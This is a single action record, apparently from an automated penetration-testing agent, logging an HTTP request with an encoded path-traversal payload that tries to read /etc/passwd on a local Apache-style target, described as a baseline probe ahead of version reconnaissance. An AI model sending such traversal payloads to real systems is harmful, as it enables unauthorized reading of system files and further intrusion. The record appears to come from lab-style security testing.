# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送/icons/和/manual/路径穿越探测请求建立非CGI基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 期望获取icons和manual目录的响应状态码用于基线对比","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32835/icons/.%2e/%2e%2e/etc/passwd"},"human_readable_thought":"发送/icons/和/manual/路径穿越探测请求建立非CGI基线","identifier":"icons_manual_baseline_check","next_movements":[{"id":"recon_apache_version","op":"doing"}]}
```

